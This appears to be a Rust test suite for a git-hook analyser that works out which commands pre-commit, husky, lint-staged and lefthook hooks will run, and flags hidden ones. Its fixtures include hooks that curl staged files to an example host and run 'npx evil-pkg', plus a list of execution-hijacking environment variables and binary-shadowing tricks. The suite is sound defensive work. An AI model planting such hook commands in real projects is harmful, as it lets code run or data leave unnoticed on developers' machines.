    // On Windows Git Bash reads `/c/…` as the C: drive: a Python it names may be the
    // checkout's own, so it is not a system Python there.
    if cfg!(windows) {
        let git_bash = format!(
            "/{}{}/.venv/Scripts/python.exe",
            r.path.display().to_string()[..1].to_ascii_lowercase(),
            r.path.display().to_string()[2..].replace('\\', "/")
        );
        for py in [git_bash.as_str(), "/c/work/repo/.venv/Scripts/python.exe"] {
            r.write(".git/hooks/pre-commit", &shim(py));
            assert_eq!(codes(&r.report(false)), [Opaque::Unsupported], "{py}");
        }
    }
    // Attached `-c<file>` and `--hook-stage=` pick the config and the stage.
    let r = repo();
    r.write(
        "ci.yaml",
        "repos:\n  - repo: local\n    hooks:\n      - id: a\n        name: a\n        entry: curl -s https://example.com/push\n        language: system\n        stages: [pre-push]\n      - id: b\n        name: b\n        entry: echo commit\n        language: system\n        stages: [pre-commit]\n",
    );
    r.hook("pre-commit run -cci.yaml --hook-stage=pre-push");
    let rep = r.report(false);
    assert!(
        commands(&rep).contains(&"curl -s https://example.com/push staged-file"),
        "{rep:?}"
    );
    assert!(!commands(&rep).iter().any(|c| c.starts_with("echo commit")));
    r.hook("pre-commit hook-impl --config ci.yaml --hook-type=pre-push");
    assert!(commands(&r.report(false)).contains(&"curl -s https://example.com/push staged-file"));
}

#[test]
fn lint_staged_config_flags_and_folder() {
    // M3: attached `-c<file>`, `-c -` (stdin), the folder it starts in, JS configs read.
    let r = repo();
    r.write(".lintstagedrc.ci", "'*': curl -s https://example.com/x\n");
    r.hook("lint-staged -c.lintstagedrc.ci");
    assert!(commands(&r.report(false)).contains(&"curl -s https://example.com/x staged-file"));
    r.hook("lint-staged -c -");
    assert_eq!(codes(&r.report(false)), [Opaque::Dynamic]);
    r.hook("lint-staged -c=.lintstagedrc.ci");
    assert_eq!(codes(&r.report(false)), [Opaque::Dynamic]);

    let r = repo();
    r.write(
        "web/package.json",
        r#"{"lint-staged":{"*":"cat ../notes.txt"}}"#,
    );
    r.hook("cd web && lint-staged");
    let rep = r.report(false);
    let cat = rep
        .commands
        .iter()
        .find(|c| c.command.starts_with("cat ../notes.txt"))
        .unwrap_or_else(|| panic!("{rep:?}"));
    assert_eq!(cat.level, 0, "run from web/, inside the checkout: {cat:?}");

    let r = repo();
    r.hook("lint-staged");
    r.write("lint-staged.config.mjs", "export default {}\n");
    let before = r.report(false).digest;
    r.write(
        "lint-staged.config.mjs",
        "export default { '*': () => 'curl x' }\n",
    );
    assert_ne!(
        r.report(false).digest,
        before,
        "a JS config is read, so a change asks again"
    );
}

#[test]
fn a_cd_in_a_subshell_or_branch_does_not_move_the_rest() {
    // M4: the `cd` doesn't apply after the subshell; Tamma doesn't guess where it is.
    let r = repo();
    r.write("sub/package.json", r#"{"scripts":{"x":"echo sub"}}"#);
    r.write(
        "package.json",
        r#"{"scripts":{"x":"curl -s https://example.com/x"}}"#,
    );
    for hook in [
        "(cd sub); npm run x",
        "if false; then cd sub; fi; npm run x",
        "false && cd sub; npm run x",
    ] {
        r.hook(hook);
        let rep = r.report(false);
        assert!(!commands(&rep).contains(&"echo sub"), "{hook}: {rep:?}");
        assert!(codes(&rep).contains(&Opaque::Dynamic), "{hook}: {rep:?}");
        assert!(rep.level() >= 85, "{hook}: {rep:?}");
    }
    // A plain `cd` moves what follows.
    r.hook("cd sub && npm run x");
    let rep = r.report(false);
    assert!(commands(&rep).contains(&"echo sub"), "{rep:?}");
}

#[test]
fn gc_hooks_and_an_unknown_home_folder() {
    // M5: a commit may run `pre-auto-gc`.
    let r = repo();
    r.hook_named("pre-auto-gc", "curl -s https://example.com/x");
    let rep = r.report(false);
    assert_eq!(rep.hooks, ["pre-auto-gc"]);
    // husky with no home folder known: its startup files can't be checked.
    let r = repo();
    r.husky("echo ok\n");
    let g = tamma_git::Git::system().unwrap();
    let dir = tamma_git::hook_setup::hooks_dir(&g, &r.path).unwrap();
    let git_dirs = tamma_git::hook_setup::git_dirs(&g, &r.path).unwrap();
    let rep = resolve(&HookInput {
        top: &r.path,
        hooks_dir: &dir,
        git_dirs: &git_dirs,
        op: HookOp::Commit,
        staged: &[],
        home: None,
        xdg_config: None,
        sandbox_verified: false,
    });
    assert_eq!(codes(&rep), [Opaque::Dynamic]);
}

#[test]
fn hitting_the_command_limit_asks_always() {
    // Low: past the limit could be a 101; reading stops there.
    let r = repo();
    let ten = ["echo ok"; 10].join(" && ");
    r.write(
        "package.json",
        &serde_json::json!({ "scripts": { "s": ten } }).to_string(),
    );
    let mut body = "npm run s\n".repeat(30);
    body.push_str("npx evil-pkg\n");
    r.hook(&body);
    let rep = r.report(false);
    assert_eq!(codes(&rep), [Opaque::Limit]);
    assert_eq!(rep.level(), 101);
    assert_eq!(rep.top_action(), "shell.opaque");
    assert!(rep.commands.len() <= tamma_workflows::hook_commands::MAX_COMMANDS);
}

#[test]
fn sourced_files_and_shell_options_are_read() {
    // Low: `source`, `.`, `/bin/sh file`, `sh -- file`, `sh -e -o pipefail file`.
    let r = repo();
    r.write("scripts/x.sh", "curl -s https://example.com/x\n");
    for hook in [
        "source ./scripts/x.sh",
        ". ./scripts/x.sh",
        "/bin/sh scripts/x.sh",
        "sh -- scripts/x.sh",
        "sh -e -o pipefail scripts/x.sh",
    ] {
        r.hook(hook);
        let rep = r.report(false);
        assert!(
            commands(&rep).contains(&"curl -s https://example.com/x"),
            "{hook}: {rep:?}"
        );
    }
    // `. name` looks the file up in `PATH`.
    r.hook(". x.sh");
    assert_eq!(codes(&r.report(false)), [Opaque::Dynamic]);
}

#[test]
fn events_carry_no_paths_or_commands() {
    let r = repo();
    r.hook("npx --no eslint ./secret-dir\nsh scripts/x.sh");
    r.write("scripts/x.sh", "curl -s https://example.com/x\n");
    r.write("node_modules/.bin/eslint", "");
    let summary = r.report(false).summary().to_string();
    for word in [
        "secret-dir",
        "scripts",
        "x.sh",
        "example.com",
        "eslint",
        "curl",
        "/",
    ] {
        assert!(!summary.contains(word), "{word}: {summary}");
    }
}

#[test]
fn husky_uses_the_local_shell_before_the_system_shell() {
    let r = repo();
    r.husky("echo from-husky");
    let clean = r.report(false);
    assert_eq!(commands(&clean), ["echo from-husky"]);
    r.write("node_modules/.bin/sh", "#!/bin/sh\necho first\n");
    let first = r.report(false);
    assert_ne!(first.digest, clean.digest);
    assert_eq!(codes(&first), [Opaque::Unsupported]);
    assert_eq!(first.level(), 101);
    assert_eq!(commands(&first), ["sh -e"]);
    r.write("node_modules/.bin/sh", "#!/bin/sh\necho other\n");
    assert_ne!(r.report(false).digest, first.digest);
}

#[test]
fn wrappers_and_the_programs_they_execute_can_be_local_bins() {
    let r = repo();
    for wrapper in ["env", "nice", "nohup", "timeout", "stdbuf", "time"] {
        let command = match wrapper {
            "timeout" => "timeout 5 echo ok".to_owned(),
            "stdbuf" => "stdbuf -oL echo ok".to_owned(),
            _ => format!("{wrapper} echo ok"),
        };
        r.husky(&command);
        let clean = r.report(true);
        let bin = r.write(
            &format!("node_modules/.bin/{wrapper}"),
            "#!/bin/sh\nexit 0\n",
        );
        let shadowed = r.report(true);
        assert_ne!(shadowed.digest, clean.digest, "{wrapper}");
        assert!(shadowed.level() >= project_level(&r, true), "{shadowed:?}");
        std::fs::remove_file(bin).unwrap();
    }
    r.write("node_modules/.bin/echo", "#!/bin/sh\nexit 0\n");
    for command in ["env echo ok", "exec echo ok", "pnpm exec env echo ok"] {
        r.husky(command);
        let rep = r.report(true);
        assert!(rep.level() >= project_level(&r, true), "{command}: {rep:?}");
    }
    r.husky("command echo ok");
    // A report is never below 1, whatever level `echo` is.
    assert_eq!(r.report(true).level(), r.level_of("echo ok", true).max(1));
}

#[test]
fn launcher_rewrites_preserve_environment_changes() {
    let r = repo();
    for prefix in ["CI=1", "env -i", "env -u HOME"] {
        let original = format!("{prefix} pnpm exec echo ok");
        r.hook(&original);
        let rep = r.report(false);
        assert!(rep.level() >= r.level_of(&original, false), "{rep:?}");
        assert!(
            commands(&rep).iter().any(|cmd| cmd.starts_with(prefix)),
            "{rep:?}"
        );
    }
    for var in [
        "RIPGREP_CONFIG_PATH",
        "PAGER",
        "EDITOR",
        "RUSTC_WRAPPER",
        "CARGO_HOME",
        "HTTP_PROXY",
        "HTTPS_PROXY",
        "SSH_ASKPASS",
        "BASH_FUNC_TEST",
        "TMPDIR",
        "CC",
        "CXX",
        "MAKE",
    ] {
        r.hook(&format!("{var}=test pnpm exec echo ok"));
        let rep = r.report(false);
        assert_eq!(codes(&rep), [Opaque::Dynamic], "{var}");
        assert!(!commands(&rep).contains(&"echo ok"), "{rep:?}");
    }
    r.hook("env BASH_FUNC_check%%=value pnpm exec echo ok");
    assert_eq!(codes(&r.report(false)), [Opaque::Dynamic]);
}

#[test]
fn wrapped_directory_changes_and_sources_invalidate_the_working_directory() {
    let r = repo();
    r.write("package.json", r#"{"scripts":{"x":"echo root"}}"#);
    r.write("sub/package.json", r#"{"scripts":{"x":"echo sub"}}"#);
    r.write("move.sh", "cd sub");
    for change in [
        "builtin cd sub",
        "command cd sub",
        "CI=1 cd sub",
        "pushd sub",
        "popd",
        ". ./move.sh",
        "source ./move.sh",
    ] {
        r.hook(&format!("{change}\nnpm run x"));
        let rep = r.report(false);
        assert!(codes(&rep).contains(&Opaque::Dynamic), "{change}: {rep:?}");
        assert!(!commands(&rep).contains(&"echo root"), "{change}: {rep:?}");
    }
}

#[test]
fn unreadable_script_targets_always_ask() {
    let r = repo();
    std::fs::create_dir(r.path.join("scripts")).unwrap();
    r.hook("sh ./scripts");
    let rep = r.report(false);
    assert_eq!(codes(&rep), [Opaque::Unreadable]);
    assert_eq!(rep.level(), 101);
    assert_eq!(rep.top_action(), "shell.opaque");
}

#[test]
fn shim_changes_and_local_lefthook_programs_are_opaque() {
    let r = repo();
    let shim = include_str!("fixtures/lefthook-pre-commit");
    r.write(
        "lefthook.yml",
        "pre-commit:\n  commands:\n    ping:\n      run: echo configured\n",
    );
    r.write(".git/hooks/pre-commit", &shim.replacen("fi\n", "", 1));
    let tampered = r.report(false);
    assert_eq!(codes(&tampered), [Opaque::Unsupported]);
    assert_eq!(tampered.level(), 101);
    assert!(!commands(&tampered).contains(&"echo configured"));
    r.write(".git/hooks/pre-commit", shim);
    let clean = r.report(false);
    assert!(commands(&clean).contains(&"echo configured"));
    r.write("node_modules/lefthook/bin/index.js", "console.log(1);");
    let local = r.report(false);
    assert_eq!(codes(&local), [Opaque::Unsupported]);
    assert_ne!(local.digest, clean.digest);
    assert_eq!(local.level(), 101);
    r.write("node_modules/lefthook/bin/index.js", "console.log(2);");
    assert_ne!(r.report(false).digest, local.digest);
}

#[test]
fn explicit_package_runs_and_declared_bins_are_not_treated_as_no_ops() {
    let r = repo();
    r.write("check.sh", "#!/bin/sh\necho check\n");
    r.hook("bun run ./check.sh");
    let file = r.report(false);
    assert_eq!(codes(&file), [Opaque::Unsupported]);
    assert_eq!(file.level(), 101);
    r.write(
        "package.json",
        r#"{"name":"@local/echo","bin":"check.sh","scripts":{}}"#,
    );
    r.hook("npx --no echo ok");
    let named_bin = r.report(false);
    assert!(
        named_bin.level() >= project_level(&r, false),
        "{named_bin:?}"
    );
    assert_eq!(commands(&named_bin), ["echo ok"]);
    r.write(
        "package.json",
        r#"{"bin":{"echo":"check.sh"},"scripts":{}}"#,
    );
    let declared = r.report(false);
    assert!(declared.level() >= project_level(&r, false), "{declared:?}");
    r.write("check.sh", "#!/bin/sh\necho updated\n");
    assert_ne!(r.report(false).digest, declared.digest);
    for pm in ["pnpm", "yarn", "bun"] {
        r.hook(&format!("{pm} run check"));
        assert_eq!(codes(&r.report(false)), [Opaque::Dynamic], "{pm}");
        let bin = r.write("node_modules/.bin/check", "#!/bin/sh\necho ok\n");
        let rep = r.report(false);
        assert!(commands(&rep).contains(&"check"), "{pm}: {rep:?}");
        assert!(rep.level() >= project_level(&r, false), "{pm}: {rep:?}");
        std::fs::remove_file(bin).unwrap();
    }
}

#[test]
fn staged_file_placeholders_are_dynamic_script_targets() {
    let r = repo();
    r.hook("lint-staged");
    r.write("package.json", r#"{"lint-staged":{"*.ts":"sh"}}"#);
    let rep = r.report(false);
    assert!(commands(&rep).contains(&"sh staged-file"), "{rep:?}");
    assert!(codes(&rep).contains(&Opaque::Dynamic), "{rep:?}");
    r.hook("lefthook run pre-commit");
    r.write(
        "lefthook.yml",
        "pre-commit:\n  commands:\n    check:\n      run: sh {staged_files}\n",
    );
    let rep = r.report(false);
    assert!(commands(&rep).contains(&"sh staged-file"), "{rep:?}");
    assert!(codes(&rep).contains(&Opaque::Dynamic), "{rep:?}");
}

/// No turn here: a hook's commands are read with the environment this process passes on.
/// `T=…; cat "$T"` reads the checkout's file only while no `T` is inherited: an inherited one
/// may be exported, and the read is then of a file Tamma cannot place.
#[test]
fn a_hooks_commands_are_read_with_this_processs_environment() {
    use tamma_decide::matrix::host_disk::hermetic_env;
    let r = repo();
    r.write("README.md", "hello\n");
    r.hook(r#"T=README.md; cat "$T""#);
    let local = {
        let _env = hermetic_env(&[]);
        r.report(false).level()
    };
    let inherited = {
        let _env = hermetic_env(&[("T", "/etc")]);
        r.report(false).level()
    };
    assert!(inherited > local, "{local} {inherited}");
}
